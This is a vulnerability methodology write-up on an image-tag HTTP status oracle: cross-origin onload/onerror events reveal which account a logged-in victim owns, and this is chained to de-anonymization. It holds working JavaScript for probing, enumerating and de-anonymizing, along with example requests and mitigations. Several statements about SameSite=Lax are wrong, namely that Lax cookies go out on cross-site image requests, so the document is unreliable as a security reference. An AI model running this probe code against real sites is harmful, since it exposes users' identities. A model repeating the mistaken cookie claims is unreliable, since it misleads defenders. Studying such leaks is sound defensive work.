# Image Tag HTTP Status Code Oracle for Cross-Origin Resource Ownership Inference

**Severity:** P3 (user identity/ownership inference via side-channel)

## Overview

App returning different HTTP status codes per resource ownership (200 for own, 403 for others', 404 for non-existent) → cross-origin attacker page probes with `<img>` element. `onload` = 200 (owns resource); `onerror` = 403/404 (doesn't own). Attacker cannot read body — event type is entire signal. Chain: oracle → ownership confirmation → identifier-to-account link → identity resolution via public records → de-anonymization.

## Indicators of Vulnerability

- Authenticated API/resource endpoint returns `200` for own resources, `403` for others', `404` for non-existent (vs. uniform response)
- Session cookies not `SameSite=Strict` → browser sends on cross-origin subresource requests
- Target serves image endpoints, thumbnails, or any URL loadable as `<img>` src
- Resource identifiers (usernames, user IDs, record IDs) enumerable or externally known

## Exploitation Methodology

### Step 1: ID Ownership-Differentiated Status Codes

```
# As resource owner:
GET /api/users/alice/private-resource HTTP/1.1
Cookie: session=<alice-token>
→ HTTP 200 OK

# As different user:
GET /api/users/alice/private-resource HTTP/1.1
Cookie: session=<bob-token>
→ HTTP 403 Forbidden

# Non-existent resource:
GET /api/users/nonexistent/private-resource HTTP/1.1
Cookie: session=<bob-token>
→ HTTP 404 Not Found
```

200/403/404 differentiation = oracle. Even 200/403 split alone is sufficient.

### Step 2: Confirm Cross-Origin Cookie Transmission

```
Set-Cookie: session=abc123; SameSite=Lax; Secure; HttpOnly
```

`SameSite=Lax` sends on subresource requests. `SameSite=Strict` blocks all cross-origin cookie transmission.

### Step 3: Build Image Tag Oracle

```javascript
function probe(resourceUrl) {
  return new Promise((resolve) => {
    const img = new Image();
    img.onload  = () => resolve(true);   // HTTP 200 — victim owns resource
    img.onerror = () => resolve(false);  // HTTP 403 or 404
    img.src = resourceUrl;
  });
}
```

`onload` fires on 2xx; `onerror` fires on 4xx/5xx — even for cross-origin images where content is inaccessible.

### Step 4: Enumerate Identifiers

```javascript
async function enumerateOwnership(knownIdentifiers, resourceTemplate) {
  for (const identifier of knownIdentifiers) {
    const resourceUrl = resourceTemplate.replace('{id}', identifier);
    const owned = await probe(resourceUrl);
    if (owned) {
      console.log(`Match: victim's account associated with: ${identifier}`);
      return identifier;
    }
  }
  return null;
}

const knownUsernames = ['alice', 'bob', 'carol', 'dave'];
const template = 'https://target.example.com/api/users/{id}/avatar';
const match = await enumerateOwnership(knownUsernames, template);
```

### Step 5: Chain to Identity (De-anonymization)

```javascript
async function deanonymize(publicIdentifiers, apiTemplate) {
  for (const identifier of publicIdentifiers) {
    const url = apiTemplate.replace('{id}', encodeURIComponent(identifier));
    const owned = await probe(url);
    if (owned) {
      return {
        identifier,
        message: `Victim's account linked to public identifier: ${identifier}`
      };
    }
  }
}

// Phase 2: look up identifier in public registry (blockchain explorer, public profile, forum)
```

Chain: status code oracle → ownership confirmation → identifier-to-account link → identity resolution.

## Example Requests and Responses

```
GET /api/users/alice/avatar HTTP/1.1
Host: target.example.com
Cookie: session=<victim-session>   ← sent automatically (SameSite=Lax)
Referer: https://attacker.example.com/
Sec-Fetch-Site: cross-site
Sec-Fetch-Mode: no-cors
```

Victim IS `alice`:
```
HTTP/1.1 200 OK
Content-Type: image/png
→ img.onload fires → oracle returns true
```

Victim is NOT `alice`:
```
HTTP/1.1 403 Forbidden
→ img.onerror fires → oracle returns false
```

## Validation and Impact Demonstration

**What this enables:**
- **De-anonymization**: link public pseudonymous identifier (wallet address, anonymous ID, username) to real logged-in account
- **Ownership inference**: determine which resources/assets/records victim's account owns
- **Account correlation**: probe two identifiers; if both return 200 → same account
- **Targeted social engineering**: known identifier → craft phishing lures specific to victim's assets

### Distinguishing 403 vs 404

Both produce `onerror`. For 3-state oracle: use `fetch` with `mode: 'no-cors'` and observe network vs. application error type, or use timing differences.

### SameSite Cookie Behavior

| Setting | Cross-origin `<img>` sends cookie? | Cross-origin `fetch` sends cookie? |
|--------------------|-------------------------------------|-------------------------------------|
| No SameSite attr | Yes | Yes (with `credentials: 'include'`) |
| `SameSite=None` | Yes | Yes (with `credentials: 'include'`) |
| `SameSite=Lax` | Context-dependent (usually yes for img) | No (unless top-level nav) |
| `SameSite=Strict` | No | No |

## Key Takeaways

- Ownership-differentiated status codes leak info even when response bodies inaccessible — `onload`/`onerror` encodes status class.
- Only requires victim to visit attacker page while logged into target; no further interaction.
- `SameSite=Lax` (browser default) doesn't fully prevent on subresource requests — `SameSite=Strict` required.
- De-anonymization chain broadly applicable wherever pseudonymous identifiers can be probed against authenticated endpoints.
- Scales: hundreds of `<img>` probes complete in seconds.
- Mitigations: `SameSite=Strict` session cookies; uniform status codes regardless of ownership (always 404 for cross-user); `Cross-Origin-Resource-Policy: same-origin`; `Fetch Metadata` policy checking `Sec-Fetch-Site: cross-site`.
